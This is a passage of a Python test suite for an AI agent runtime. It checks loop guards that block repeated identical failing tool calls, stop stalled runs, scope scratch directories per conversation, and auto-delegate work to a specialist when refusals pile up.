    out, types, events = _cap_rt(script, _CAP_MSG,
                                 agent_cfg={"max_bounces_per_answer": 1})
    guards = [t for t in types if t in _GUARD_EVENTS]
    assert guards == ["requirements_gate", "deliverable_check", "bounce_cap"]
    cap_ev = next(e for e in events if e["type"] == "bounce_cap")
    assert cap_ev["data"]["guard"] == "markup"
    assert cap_ev["data"]["fallback"] is True
    assert out["answer"] == "12000"


# ---- repeat-error hard block: the (N+1)th identical (tool, args, error) ----
# ---- failure is REFUSED at dispatch instead of executing (live:          ----
# ---- gaia-e142056d ran code.check 26× into the same closed-tool error)   ----

class _RepeatErr:
    """Erroring tool that counts executions — the repeat-error block must
    refuse the 4th identical call WITHOUT running it. poll_safe like
    job.status: exempt from the exact-duplicate guard by design, so the
    repeat block is the guard under test."""
    private = False
    poll_safe = True

    def __init__(self, name, outcomes):
        self.name = name
        self.outcomes = list(outcomes)
        self.exec_count = 0

    def needs_confirmation(self, args, ctx): return False

    def to_openai_schema(self):
        return {"type": "function", "function": {"name": self.name, "description": "",
                                                 "parameters": {}}}

    async def execute(self, args, ctx):
        self.exec_count += 1
        err = self.outcomes.pop(0) if self.outcomes else "boom"
        if err is not None:
            return ToolResult(status="error", tool_name=self.name,
                              result=None, error=err)
        return ToolResult(status="ok", tool_name=self.name,
                          result={"state": "done"})


def _repeat_rt(script, tool, **lg):
    reg = _Registry([], real={tool.name: tool})
    rt, seen = _runtime(reg, script)
    rt._poll_safe = {tool.name}  # the fake runtime skips poll_safe discovery
    rt.config["loop_guard"] = {"max_rejections": 6, **lg}
    events = []

    async def on_event(ev):
        events.append(ev)
    out = asyncio.run(rt.run("repeat loop", work_root=tempfile.mkdtemp(),
                             on_event=on_event, is_admin=True))
    tool_msgs = [m for msgs in seen for m in msgs if m.get("role") == "tool"]
    return out, tool_msgs, events


def test_repeat_error_fourth_identical_call_refused_without_executing():
    """Three identical failures run and count; the 4th identical attempt is
    refused at dispatch — the tool never executes — with a change-approach
    error and a repeat_blocked event."""
    tool = _RepeatErr("code.check", ["no such check: x"] * 10)
    script = [_tc("code.check", '{"command":"run the check"}')] * 4 \
        + [_final("gave up")]
    out, msgs, events = _repeat_rt(script, tool)
    assert out["status"] == "ok"
    assert tool.exec_count == 3, "4th identical failing call must not execute"
    blocked = [m["content"] for m in msgs if "already failed" in m["content"]]
    assert blocked, "no repeat-block refusal after 3 identical failures"
    assert "blocked: 'code.check' with these arguments already failed 3 " \
           "times with the same error (no such check: x)" in blocked[-1]
    assert "change the approach or the tool" in blocked[-1]
    ev = [e for e in events if e["type"] == "repeat_blocked"]
    assert len(ev) == 1
    assert ev[0]["data"] == {"tool": "code.check", "count": 3,
                             "error": "no such check: x"}


def test_repeat_error_different_args_execute_and_success_resets_own_key():
    """Different args are a different key and run freely; a success clears
    only its own (tool, args) entry — the other key's count persists and
    still blocks at the threshold."""
    tool = _RepeatErr("job.status",
                      ["no such job", "no such job", "no such job", None,
                       "no such job", "no such job", "no such job"])
    a, b = '{"job_id":"a"}', '{"job_id":"b"}'
    script = [_tc("job.status", a),     # a fails ×1
              _tc("job.status", b),     # b fails ×1 (different args execute)
              _tc("job.status", b),     # b fails ×2
              _tc("job.status", a),     # a SUCCEEDS → only a's key resets
              _tc("job.status", b),     # b fails ×3
              _tc("job.status", b),     # b's 4th identical failure → blocked
              _tc("job.status", a),     # a again: count restarts at 1
              _final("done")]
    out, msgs, events = _repeat_rt(script, tool)
    assert out["status"] == "ok"
    assert tool.exec_count == 6, "only b's 4th identical failure is refused"
    blocked = [m["content"] for m in msgs if "already failed" in m["content"]]
    assert blocked and "'job.status'" in blocked[-1]
    ev = [e for e in events if e["type"] == "repeat_blocked"]
    assert len(ev) == 1 and ev[0]["data"]["count"] == 3


def test_repeat_error_block_disabled_with_zero():
    """hard_block_repeat_errors: 0 restores the old behavior — every
    identical failing call executes, no refusal, no event."""
    tool = _RepeatErr("job.status", ["no such job"] * 10)
    script = [_tc("job.status", '{"job_id":"x"}')] * 5 + [_final("done")]
    out, msgs, events = _repeat_rt(script, tool, hard_block_repeat_errors=0)
    assert out["status"] == "ok"
    assert tool.exec_count == 5
    assert not any("already failed" in m["content"] for m in msgs)
    assert not any(e["type"] == "repeat_blocked" for e in events)


def test_repeat_error_block_covers_dispatch_closed_tool_error():
    """The gaia-e142056d loop: the brain re-issuing code.check into the
    dispatch-mode closed-tool error. The block refusal carries the original
    error text, so the specialist.delegate redirect survives."""
    closed = ("inline implementation is closed for this run — call "
              "`specialist.delegate` with a complete, standalone task, "
              "then verify its report")
    tool = _RepeatErr("code.check", [closed] * 10)
    script = [_tc("code.check", '{"command":"cat > f.py <<EOF\\nx=1\\nEOF"}')] * 4 \
        + [_final("gave up")]
    out, msgs, events = _repeat_rt(script, tool)
    assert out["status"] == "ok"
    assert tool.exec_count == 3
    blocked = [m["content"] for m in msgs if "already failed" in m["content"]]
    assert blocked, "no repeat-block refusal for the closed-tool loop"
    assert "specialist.delegate" in blocked[-1], \
        "the redirect wording must survive inside the block message"
    ev = [e for e in events if e["type"] == "repeat_blocked"]
    assert len(ev) == 1 and "specialist.delegate" in ev[0]["data"]["error"]


# ---- stall hard-stop: after the FINAL stall-ladder rung, every tool call ----
# ---- but delegate/ask is refused at dispatch until real progress disarms  ----
# ---- (bakeoff lesson 9: 14+ tool calls over 47 minutes past the last      ----
# ---- warning — varying calls, no errors, just spinning)                   ----

class _StallReader:
    """Read-only stub that never makes progress: read_only means a success
    never bumps the mutation generation, so every call is a no-progress turn
    — the exact frozen-brain input the stall hard-stop closes."""
    private = False
    read_only = True

    def __init__(self, name="x.read"):
        self.name = name
        self.exec_count = 0

    def needs_confirmation(self, args, ctx): return False

    def to_openai_schema(self):
        return {"type": "function", "function": {"name": self.name, "description": "",
                                                 "parameters": {}}}

    async def execute(self, args, ctx):
        self.exec_count += 1
        return ToolResult(status="ok", tool_name=self.name,
                          result={"text": "some content"})


class _EscapeStub(_StallReader):
    """Unmarked (mutating) success stub: like the real specialist.delegate /
    ask.user it bumps the mutation generation — real progress that disarms
    the hard-stop. read_only stays off on purpose (a delegate report or a
    user answer IS progress)."""
    read_only = False


def _stall_stop_rt(script, tools, **lg):
    """Real loop, fake model: default stall ladder (after=2, 3 rungs → the
    final rung fires after 6 no-progress turns) + the given loop_guard
    overrides. Returns (out, tool_messages, events, runtime, seen)."""
    reg = _Registry([], real={t.name: t for t in tools})
    rt, seen = _runtime(reg, script)
    rt.config["budgets"] = {**rt.config["budgets"], "max_iterations": 60}
    rt.config["loop_guard"] = {"max_rejections": 6, **lg}
    events = []

    async def on_event(ev):
        events.append(ev)
    out = asyncio.run(rt.run("spin without progress",
                             work_root=tempfile.mkdtemp(), on_event=on_event))
    tool_msgs = [m for msgs in seen for m in msgs if m.get("role") == "tool"]
    return out, tool_msgs, events, rt, seen


def _reads(n, start=0):
    """n no-progress reads with DISTINCT args (the duplicate guard counts
    exact repeats even in one mutation generation — vary them)."""
    return [_tc("x.read", json.dumps({"n": i})) for i in range(start, start + n)]


def test_stall_hard_stop_refuses_work_but_delegate_and_ask_pass():
    """Six no-progress turns fire the final rung and arm the stop: the next
    work call is REFUSED without executing (one stall_hard_stop arming event,
    a dispatch-phase guard_fired), while the escape hatches — specialist.
    delegate and ask.user — still execute."""
    reader = _StallReader()
    ask = _EscapeStub("ask.user")
    delegate = _EscapeStub("specialist.delegate")
    check = _EscapeStub("code.check")
    script = _reads(6) + [                     # stall 1..6 → final rung arms
        _tc("x.read", '{"n": 6}'),             # armed → refused, never runs
        _tc("ask.user", '{"questions": [{"q": "which?"}]}'),   # passes
        _tc("specialist.delegate", '{"task": "finish it"}'),   # passes
        _tc("code.check", '{"command": "verify"}'),  # verify-the-delegate
        _final("done"),
    ]
    out, msgs, events, rt, seen = _stall_stop_rt(
        script, [reader, ask, delegate, check])
    assert out["status"] == "ok"
    assert reader.exec_count == 6, "the 7th read must be refused pre-exec"
    assert ask.exec_count == 1, "ask.user is an escape hatch"
    assert delegate.exec_count == 1, "specialist.delegate is an escape hatch"
    refused = {m["content"] for m in msgs
               if "stalled (stall_hard_stop guard)" in m["content"]}
    assert len(refused) == 1, "exactly one stall refusal (the work call)"
    refusal = next(iter(refused))
    assert "no progress in 6 turns" in refusal
    assert "delegate the remaining work (specialist.delegate)" in refusal
    assert "ask the user (ask.user)" in refusal
    assert "give your final answer" in refusal
    armed = [e for e in events if e["type"] == "stall_hard_stop"]
    assert len(armed) == 1 and armed[0]["data"]["armed"] is True
    fired = [e for e in events if e["type"] == "guard_fired"
             and e["data"].get("name") == "stall_hard_stop"]
    assert any(f["data"]["phase"] == "dispatch" for f in fired)


def test_stall_hard_stop_progress_disarms():
    """A successful specialist.delegate while armed is real progress (it
    bumps the mutation generation — the ladder's own reset signal): the stop
    disarms and work tools execute again."""
    reader = _StallReader()
    delegate = _EscapeStub("specialist.delegate")
    check = _EscapeStub("code.check")
    script = _reads(6) + [                     # → final rung arms
        _tc("x.read", '{"n": 6}'),             # armed → refused
        _tc("specialist.delegate", '{"task": "do the work"}'),  # progress
        _tc("code.check", '{"command": "verify"}'),  # verify-the-delegate
        _tc("x.read", '{"n": 7}'),             # disarmed → executes again
        _final("done"),
    ]
    out, msgs, events, rt, seen = _stall_stop_rt(
        script, [reader, delegate, check])
    assert out["status"] == "ok"
    assert delegate.exec_count == 1
    assert reader.exec_count == 7, "work tool must run again after progress"
    refused = {m["content"] for m in msgs
               if "stalled (stall_hard_stop guard)" in m["content"]}
    assert len(refused) == 1, "only the call made while armed is refused"


def test_stall_hard_stop_bookkeeping_passes_without_disarming():
    """Bookkeeping (todos) is an escape hatch but NOT progress: it executes
    while armed, and the stop stays armed — a following work call is still
    refused (live: bonsai code-refactor burned 8 iterations retrying refused
    todos calls after the work was done, blowing the eval iteration cap)."""
    reader = _StallReader()
    todos = _StallReader("todos")      # read_only: never bumps mutation_gen
    script = _reads(6) + [                     # → final rung arms
        _tc("todos", '{"items": []}'),         # armed → bookkeeping passes
        _tc("x.read", '{"n": 6}'),             # still armed → refused
        _final("done"),
    ]
    out, msgs, events, rt, seen = _stall_stop_rt(script, [reader, todos])
    assert out["status"] == "ok"
    assert todos.exec_count == 1, "bookkeeping executes through the stop"
    assert reader.exec_count == 6, "work tool after todos is still refused"
    refused = {m["content"] for m in msgs
               if "stalled (stall_hard_stop guard)" in m["content"]}
    assert len(refused) == 1, "the work call is refused; todos is not"


class _VerifiedDelegate(_EscapeStub):
    """specialist.delegate stub whose result carries the deterministic
    verified=True flag (the real tool's authored-check verdict)."""

    def __init__(self):
        super().__init__("specialist.delegate")

    async def execute(self, args, ctx):
        self.exec_count += 1
        return ToolResult(status="ok", tool_name=self.name,
                          result={"agent": "coder", "status": "ok",
                                  "verified": True, "answer": "done"})


def test_stall_hard_stop_disabled_keeps_nudges_only():
    """loop_guard.stall_hard_stop: false preserves the old behavior — the
    ladder nudges (rungs still fire) but no tool call is ever refused and no
    arming event is emitted."""
    reader = _StallReader()
    script = _reads(8) + [_final("done")]      # 2 reads past the final rung
    out, msgs, events, rt, seen = _stall_stop_rt(
        script, [reader], stall_hard_stop=False)
    assert out["status"] == "ok"
    assert reader.exec_count == 8, "disabled: every call executes"
    assert not any("stall_hard_stop" in m["content"] for m in msgs)
    assert not any(e["type"] == "stall_hard_stop" for e in events)
    assert any(e["type"] == "stall_check" for e in events), \
        "the ladder itself (nudges) must still fire"


def test_stall_hard_stop_never_changes_exposed_tool_schema():
    """Prompt-cache safety: arming the stop must NOT shrink the exposed tool
    list mid-run — the chat template renders tools before history, so any
    change would invalidate the whole prefix. Refusal is at call time only."""
    reader = _StallReader()
    delegate = _EscapeStub("specialist.delegate")
    script = _reads(6) + [
        _tc("x.read", '{"n": 6}'),             # armed → refused
        _tc("x.read", '{"n": 7}'),             # still armed → refused
        _final("done"),
    ]
    reg = _Registry([], real={t.name: t for t in (reader, delegate)})
    rt, seen = _runtime(reg, script)
    rt.config["budgets"] = {**rt.config["budgets"], "max_iterations": 60}
    # auto_delegate_after: 0 pins the pre-escalation behavior — with the
    # default (2), the second refusal now wraps the run up with tools OFF
    # (covered by test_stall_hard_stop_unsalvageable_escalates_to_wrap_up),
    # which is a legitimate schema change and not what this test guards.
    rt.config["loop_guard"] = {"max_rejections": 6, "auto_delegate_after": 0}
    schemas = []
    real_turn = rt._model_turn

    async def cap_turn(messages, tools_schema, model=None, think=True,
                       sampling=None):
        schemas.append([s["function"]["name"] for s in tools_schema])
        return await real_turn(messages, tools_schema, model=model,
                               think=think, sampling=sampling)
    rt._model_turn = cap_turn
    events = []

    async def on_event(ev):
        events.append(ev)
    out = asyncio.run(rt.run("spin without progress",
                             work_root=tempfile.mkdtemp(), on_event=on_event))
    assert out["status"] == "ok"
    assert any(e["type"] == "stall_hard_stop" for e in events), \
        "the stop must actually arm mid-run (else the check is vacuous)"
    assert reader.exec_count == 6, "both post-arming reads are refused"
    assert len(schemas) >= 8
    assert all(s == schemas[0] for s in schemas), \
        "exposed tool schema must be identical before/after arming"


class _TmpProbe:
    """Reports the ctx.tmp_root it ran with — scratch-path assertions."""
    private = False
    name = "x.tmprobe"

    def needs_confirmation(self, args, ctx): return False

    def to_openai_schema(self):
        return {"type": "function", "function": {"name": self.name, "description": "",
                                                 "parameters": {}}}

    seen: list = []

    async def execute(self, args, ctx):
        type(self).seen.append(str(ctx.tmp_root))
        return ToolResult(status="ok", result={"ok": True})


def test_scratch_key_scopes_the_stable_scratch(tmp_path):
    """Audit #23 C1: project chats share the (owner, project) files root as
    work_root — an unkeyed <wr>/.tmp/scratch wiped at run start meant two
    concurrent chats deleted each other's temp files. scratch_key scopes
    the wipe per conversation; both dirs survive side by side."""
    _TmpProbe.seen = []
    reg = _Registry([], real={"x.tmprobe": _TmpProbe()})
    rt, _ = _runtime(reg, [_tc("x.tmprobe", "{}"), _final("a"),
                           _tc("x.tmprobe", "{}"), _final("b")])
    asyncio.run(rt.run("one", work_root=str(tmp_path), scratch_key="chat-a"))
    asyncio.run(rt.run("two", work_root=str(tmp_path), scratch_key="chat-b"))
    assert Path(_TmpProbe.seen[0]).parts[-3:] == (".tmp", "scratch", "chat-a")
    assert Path(_TmpProbe.seen[1]).parts[-3:] == (".tmp", "scratch", "chat-b")
    assert Path(_TmpProbe.seen[0]).exists() and Path(_TmpProbe.seen[1]).exists()


def test_child_runs_key_scratch_by_run_id(tmp_path):
    """A delegated child shares the parent's work_root and would wipe the
    parent's scratch at ITS start — children auto-key by their run_id."""
    _TmpProbe.seen = []
    reg = _Registry([], real={"x.tmprobe": _TmpProbe()})
    rt, _ = _runtime(reg, [_tc("x.tmprobe", "{}"), _final("done")])
    asyncio.run(rt.run("child", work_root=str(tmp_path), depth=1,
                       run_id="child-run-1"))
    assert Path(_TmpProbe.seen[0]).parts[-3:] == (
        ".tmp", "scratch", "child-run-1")


def test_unkeyed_top_level_scratch_unchanged(tmp_path):
    """No key + depth 0 → the legacy shared <wr>/.tmp/scratch (eval runner
    workspaces are per-case; CLI has no work_root at all)."""
    _TmpProbe.seen = []
    reg = _Registry([], real={"x.tmprobe": _TmpProbe()})
    rt, _ = _runtime(reg, [_tc("x.tmprobe", "{}"), _final("done")])
    asyncio.run(rt.run("plain", work_root=str(tmp_path)))
    assert Path(_TmpProbe.seen[0]).parts[-2:] == (".tmp", "scratch")


# ---- auto-delegate: a delegate-pointing refusal streak makes the harness ----
# ---- run specialist.delegate itself (bakeoff blind-spot autopsy: small    ----
# ---- brains retry the blocked call past 10+ explicit rejections, then     ----
# ---- collapse into a literal <tool_call> string at wrap-up)               ----

class _AutoDelegateStub(_StallReader):
    """Mutating specialist.delegate stand-in — a report IS progress."""

    read_only = False

    def __init__(self, name="specialist.delegate"):
        super().__init__(name)
        self.last_args = None

    async def execute(self, args, ctx):
        self.exec_count += 1
        self.last_args = args
        return ToolResult(status="ok", tool_name=self.name,
                          result={"text": "specialist report: regex.txt written"})


def _patch_delegate_route(monkeypatch, plan=None):
    """strength_route is imported inside the loop closures — patch the source."""
    import tools.model.catalog as cat
    if plan is None:
        plan = {"alias": "spec", "mode": "live", "preset": "x"}

    async def fake(config, tag):
        return plan
    monkeypatch.setattr(cat, "strength_route", fake)


def _auto_delegate_msgs(seen):
    return [m["content"] for turns in seen for m in turns
            if m.get("role") == "system"
            and "[loop guard] Blocked-call streak" in (m.get("content") or "")]


def test_auto_delegate_fires_on_refusal_streak(monkeypatch):
    """Six no-progress reads arm the hard-stop; the first refusal explains,
    the SECOND refusal (auto_delegate_after=2 default) makes the harness
    delegate itself: the stub runs once with a de-anchored raw-request brief,
    the report lands as a system note, and the gates disarm."""
    reader = _StallReader()
    delegate = _AutoDelegateStub()
    check = _EscapeStub("code.check")
    script = _reads(6) + [
        _tc("x.read", '{"n": 6}'),              # refused #1 (verbose)
        _tc("x.read", '{"n": 7}'),              # refused #2 → auto-delegate
        _tc("code.check", '{"command": "verify"}'),  # verify-the-delegate
        _final("done"),
    ]
    _patch_delegate_route(monkeypatch)
    out, msgs, events, rt, seen = _stall_stop_rt(
        script, [reader, delegate, check])
    assert out["status"] == "ok"
    assert reader.exec_count == 6, "both post-arming reads are refused"
    assert delegate.exec_count == 1, "the harness must delegate at the streak"
    brief = delegate.last_args["task"]
    assert "AUTO-DELEGATED BY THE LOOP GUARD" in brief
    assert "ORIGINAL REQUEST" in brief and "spin without progress" in brief
    assert delegate.last_args.get("strength"), "a harness-picked strength routes it"
    assert delegate.last_args.get("_trigger") == "auto"
    assert check.exec_count == 1, "gates disarm after a successful hand-over"
    fired = [e for e in events if e["type"] == "auto_delegate"]
    assert len(fired) == 1 and fired[0]["data"]["status"] == "ok"
    assert _auto_delegate_msgs(seen), "the specialist report must reach history"
    transcript = seen[-1]
    note_idx = next(i for i, m in enumerate(transcript)
                    if "[loop guard] Blocked-call streak" in (m.get("content") or ""))
    assert transcript[note_idx - 1]["role"] == "tool", (
        "the auto-delegate note must follow the current turn's tool results")
    tool_txt = [m["content"] for m in msgs]
    assert any("stalled (stall_hard_stop guard)" in c for c in tool_txt), \
        "the first refusal stays verbose"
    assert any("BLOCKED (stall hard-stop" in c for c in tool_txt), \
        "repeat refusals use the minimal string"


def test_auto_delegate_includes_prior_vision_observation(monkeypatch):
    """A stalled image task hands the child direct vision evidence, not just
    the original request (live: gaia-cca530fc re-read the board with ASCII)."""
    class _VisionStub(_StallReader):
        async def execute(self, args, ctx):
            self.exec_count += 1
            return ToolResult(status="ok", tool_name=self.name,
                              result="d8: black rook; h5: white queen")

    vision = _VisionStub("llm.call")
    reader = _StallReader()
    delegate = _AutoDelegateStub()
    check = _EscapeStub("code.check")
    script = [_tc("llm.call", '{"task":"read board","images":["board.png"]}')]
    script += _reads(5) + [
        _tc("x.read", '{"n": 5}'),
        _tc("x.read", '{"n": 6}'),
        _tc("code.check", '{"command": "verify"}'),
        _final("done"),
    ]
    _patch_delegate_route(monkeypatch)
    out, _, _, _, _ = _stall_stop_rt(
        script, [vision, reader, delegate, check])
    assert out["status"] == "ok"
    brief = delegate.last_args["task"]
    assert "DIRECT VISION TOOL OUTPUT" in brief
    assert "d8: black rook; h5: white queen" in brief


def test_auto_delegate_salvages_wrap_up(monkeypatch):
    """guard_max reached on the same turn as the refusal streak: the salvage
    delegation is real progress, so wrap-up (tools off) never engages and the
    run continues normally."""
    reader = _StallReader()
    delegate = _AutoDelegateStub()
    check = _EscapeStub("code.check")
    script = _reads(6) + [
        _tc("x.read", '{"n": 6}'),              # refused #1 (rejections=1)
        _tc("x.read", '{"n": 7}'),              # refused #2 → cap AND streak
        _tc("code.check", '{"command": "verify"}'),
        _tc("x.read", '{"n": 8}'),              # disarmed → executes again
        _final("done"),
    ]
    _patch_delegate_route(monkeypatch)
    out, msgs, events, rt, seen = _stall_stop_rt(
        script, [reader, delegate, check], max_rejections=2)
    assert out["status"] == "ok", "salvage must cancel the wrap-up turn"
    assert delegate.exec_count == 1
    assert reader.exec_count == 7, "work tools run again after the hand-over"


def test_auto_delegate_zero_keeps_refusal_only(monkeypatch):
    """auto_delegate_after: 0 preserves the old behavior — refusals only,
    no harness-side delegation, no auto_delegate event."""
    reader = _StallReader()
    delegate = _AutoDelegateStub()
    script = _reads(6) + [
        _tc("x.read", '{"n": 6}'),
        _tc("x.read", '{"n": 7}'),
        _final("gave up"),
    ]
    _patch_delegate_route(monkeypatch)
    out, msgs, events, rt, seen = _stall_stop_rt(
        script, [reader, delegate], auto_delegate_after=0)
    assert out["status"] == "ok"
    assert delegate.exec_count == 0
    assert not any(e["type"] == "auto_delegate" for e in events)
    assert not _auto_delegate_msgs(seen)


def test_auto_delegate_no_route_stays_silent(monkeypatch):
    """No live/swappable specialist route → silence (single-model installs
    are never pushed into same-model child spawns) — refusals only."""
    reader = _StallReader()
    delegate = _AutoDelegateStub()
    script = _reads(6) + [
        _tc("x.read", '{"n": 6}'),
        _tc("x.read", '{"n": 7}'),
        _final("gave up"),
    ]
    _patch_delegate_route(monkeypatch, plan={})
    out, msgs, events, rt, seen = _stall_stop_rt(
        script, [reader, delegate])
    assert out["status"] == "ok"
    assert delegate.exec_count == 0, "no route → no harness-side delegation"
    assert not any(e["type"] == "auto_delegate" for e in events)


def test_auto_delegate_skipped_when_wall_clock_spent(monkeypatch):
    """The refusal streak completes with the run's wall clock already spent:
    the harness must NOT fire its auto-delegate — the child budget is clamped
    to the parent's remaining allowance, so the spawn would be refused only
    AFTER the delegate tool burned a model swap to get there (eval
    gaia-cca530fc 2026-10-08: 125s swap, then the refusal). Skip straight to
    wrap-up with a guard progress note instead."""
    import time as _real_time

    class _Clock:
        def __init__(self, start):
            self.now = start

        def monotonic(self):
            return self.now

    # Seeded with the real monotonic value: Budget's started_at default_factory
    # binds time.monotonic at import time, so elapsed only tracks advances made
    # through this fake AFTER the Budget is created.
    clock = _Clock(_real_time.monotonic())
    monkeypatch.setattr("runtime.budget.time", clock)

    reader = _StallReader()
    delegate = _AutoDelegateStub()
    script = _reads(6) + [
        _tc("x.read", '{"n": 6}'),              # refused #1
        _tc("x.read", '{"n": 7}'),              # refused #2 → skip, no delegate
        _final("unreachable"),
    ]
    _patch_delegate_route(monkeypatch)
    reg = _Registry([], real={t.name: t for t in [reader, delegate]})
    rt, _seen = _runtime(reg, script)
    rt.config["budgets"] = {**rt.config["budgets"],
                            "max_iterations": 60, "max_wall_clock_s": 1000.0}
    rt.config["loop_guard"] = {"max_rejections": 6}
    base_turn = rt._model_turn
    nturns = {"n": 0}

    async def clock_turn(messages, tools_schema, model=None, think=True, sampling=None):
        nturns["n"] += 1
        # Ordinary turns cost 10s; the refusal-streak turn (the 8th) spends the
        # rest of the ceiling, so the auto-delegate pre-check sees a spent clock.
        clock.now += 2000.0 if nturns["n"] == 8 else 10.0
        return await base_turn(messages, tools_schema, model=model, think=think,
                               sampling=sampling)
    rt._model_turn = clock_turn
    events = []

    async def on_event(ev):
        events.append(ev)
    out = asyncio.run(rt.run("spin without progress",
                             work_root=tempfile.mkdtemp(), on_event=on_event))
    assert delegate.exec_count == 0, "no swap-burning delegation on a spent clock"
    assert not any(e["type"] == "auto_delegate" for e in events)
    skips = [e for e in events if e["type"] == "progress"
             and "skipping auto-delegate" in str(e.get("data", {}).get("label", ""))]
    assert skips, "the skip must surface as a guard progress note"
    assert out["status"] == "budget_exceeded"


# ---- auto-delegate progress signals (skill-load delta-fail 2026-10-07,    ----
# ---- trace e27ec9e4): the harness-side hand-over runs in the dispatch     ----
# ---- phase, before _mg_before is snapshotted, so its mutation bump was    ----
# ---- invisible to the ladder — the turn that finished the task counted    ----
# ---- as no-progress, and the missing verified marker made later rungs     ----
# ---- push "produce something" at a run that was done                      ----

class _VerifiedDelegateStub(_AutoDelegateStub):
    """Auto-delegate stand-in whose report carries the deterministic
    verified:true flag (tools/specialist/delegate.py's envelope)."""

    async def execute(self, args, ctx):
        self.exec_count += 1
        self.last_args = args
        return ToolResult(status="ok", tool_name=self.name,
                          result={"verified": True,
                                  "text": "specialist report: done, checks green"})


def _auto_delegate_rt(script, tools, monkeypatch, **lg):
    """Real loop, fake model, events captured — reaches the harness
    auto-delegate via the delegate-gate ENFORCE path (delegate_nudge_after=1
    + delegate_enforce): two rejected inline writes, zero stall-ladder
    involvement, so the post-hand-over ladder stays observable (the
    hard-stop refusal path always fires the auto-delegate only after the
    ladder's rungs are exhausted)."""
    _patch_delegate_route(monkeypatch)
    reg = _Registry([], real={t.name: t for t in tools})
    rt, seen = _runtime(reg, script)
    rt.config["budgets"] = {**rt.config["budgets"], "max_iterations": 40}
    rt.config["loop_guard"] = {"max_rejections": 6,
                               "delegate_nudge_after": 1,
                               "delegate_enforce": True, **lg}
    # A configured coder alias makes the delegate gate "route somewhere
    # stronger" (delegate_ok) — the _gate_rt pattern.
    rt.config["tools"] = {"code": {"delegate": {"model": "coder-alias"}}}
    # These tests target the ladder, not the final-answer verify bounce —
    # it would consume scripted turns.
    rt.config["agent"] = {**rt.config.get("agent", {}),
                          "verify_delegate_check": False}
    events = []

    async def on_event(ev):
        events.append(ev)
    out = asyncio.run(rt.run("build the thing",
                             work_root=tempfile.mkdtemp(), on_event=on_event))
    return out, events, seen


def test_auto_delegate_success_resets_stall_turns(monkeypatch):
    """The hand-over turn IS progress: stall_turns resets (its mutation bump
    predates the _mg_before snapshot and is invisible to the end-of-turn
    accounting). Observable as rung TIMING: without the reset rung 1 would
    fire on the turn right after the hand-over (before the first
    post-delegate read executes); with it, the first read's tool_result
    lands BEFORE rung 1's event."""
    reader = _StallReader()
    delegate = _AutoDelegateStub()          # ok payload, NO verified flag
    script = [
        _tc("fs.write", '{"path": "x.py"}'),   # rejected (enforce, after=1)
        _tc("fs.write", '{"path": "x.py"}'),   # rejected #2 → auto-delegate
        *_reads(6),                            # post-hand-over no-progress
        _final("done"),
    ]
    out, events, seen = _auto_delegate_rt(
        script, [reader, delegate,
                 _WriteTool("fs.write")], monkeypatch)
    assert out["status"] == "ok"
    assert delegate.exec_count == 1, "the harness delegated at the streak"
    i_read = next(i for i, e in enumerate(events)
                  if e["type"] == "tool_result" and e["data"].get("tool") == "x.read")
    i_rung1 = next(i for i, e in enumerate(events)
                   if e["type"] == "stall_check" and e["data"]["rung"] == 1)
    assert i_read < i_rung1, "the reset delays the ladder past the first " \
        "post-delegate turn — an invisible hand-over would fire rung 1 first"
    # Sanity: the ladder itself still works after an UNVERIFIED hand-over —
    # the run stalls on and the hard stop arms at the final rung.
    assert any(e["type"] == "stall_hard_stop" and e["data"].get("armed")
               for e in events)


def test_auto_delegate_verified_mirrors_marker(monkeypatch):
    """verified:true on the harness-side report mirrors VerifyArmGuard's
    delegate_verified (the auto-delegate bypasses the post-tool guards):
    later rungs say "answer now" (_STALL_WRAPUP) instead of "produce
    something", and the hard stop never arms — the closing code.check the
    rubric needs still executes. The ONLY delegation in this run is the
    harness's own, so the marker could only have come from the mirror."""
    reader = _StallReader()
    delegate = _VerifiedDelegateStub()
    check = _EscapeStub("code.check")
    script = [
        _tc("fs.write", '{"path": "x.py"}'),   # rejected (enforce, after=1)
        _tc("fs.write", '{"path": "x.py"}'),   # rejected #2 → auto-delegate
        *_reads(6),                            # rungs 1-3 — wrap-up text
        _tc("code.check", '{"command": "pytest -q"}'),     # must still run
        _final("done"),
    ]
    out, events, seen = _auto_delegate_rt(
        script, [reader, delegate, check,
                 _WriteTool("fs.write")], monkeypatch)
    assert out["status"] == "ok"
    assert delegate.exec_count == 1
    flat = [m.get("content") or "" for turns in seen for m in turns]
    assert any("this task is DONE" in c for c in flat), \
        "verified → the wrap-up rung text, not 'produce something'"
    assert not any(e["type"] == "stall_hard_stop" for e in events), \
        "a verified-done run never arms the stop"
    assert check.exec_count == 1, "the closing verification stays open"


def test_verified_delegate_run_never_hard_stops():
    """Defense in depth: delegated + verified → the final rung uses the
    wrap-up text and the hard stop never arms, so the closing code.check
    the rubric needs still executes (it stayed blocked before)."""
    class _VerifiedEscape(_EscapeStub):
        async def execute(self, args, ctx):
            self.exec_count += 1
            return ToolResult(status="ok", tool_name=self.name,
                              result={"verified": True,
                                      "text": "done and checked"})

    delegate = _VerifiedEscape("specialist.delegate")
    reader = _StallReader()
    check = _EscapeStub("code.check")
    script = [
        _tc("specialist.delegate", '{"task": "do it"}'),   # verified hand-over
        *_reads(6),                        # rungs 1-3 — wrap-up text, no arming
        _tc("code.check", '{"command": "pytest -q"}'),     # must still run
        _final("done"),
    ]
    out, msgs, events, rt, seen = _stall_stop_rt(
        script, [delegate, reader, check])
    assert out["status"] == "ok"
    assert not any(e["type"] == "stall_hard_stop" for e in events), \
        "a verified-done run never arms the stop"
    assert check.exec_count == 1, "the closing verification stays open"
    all_msgs = [m for turns in seen for m in turns]
    assert any("this task is DONE" in (m.get("content") or "") for m in all_msgs)
    assert any("came back verified" in (m.get("content") or "")
               and "write your final answer" in (m.get("content") or "")
               for m in all_msgs)
    assert not any("Produce a deliverable NOW" in (m.get("content") or "")
                   for m in all_msgs)
    assert any(e["type"] == "stall_check" for e in events)


def test_unverified_delegate_run_still_hard_stops():
    """The counter-case: a delegation WITHOUT the verified flag is not
    done — the ladder arms the stop as before, and code.check stays
    blocked while armed."""
    delegate = _EscapeStub("specialist.delegate")   # payload has no verified flag
    reader = _StallReader()
    check = _EscapeStub("code.check")
    script = [
        _tc("specialist.delegate", '{"task": "do it"}'),
        *_reads(6),                        # rungs 1-3 → hard stop arms
        _tc("code.check", '{"command": "pytest -q"}'),
        _final("gave up"),
    ]
    out, msgs, events, rt, seen = _stall_stop_rt(
        script, [delegate, reader, check])
    assert out["status"] == "ok"
    assert any(e["type"] == "stall_hard_stop" and e["data"].get("armed")
               for e in events)
    assert check.exec_count == 0, "verify-spin stays closed while armed"


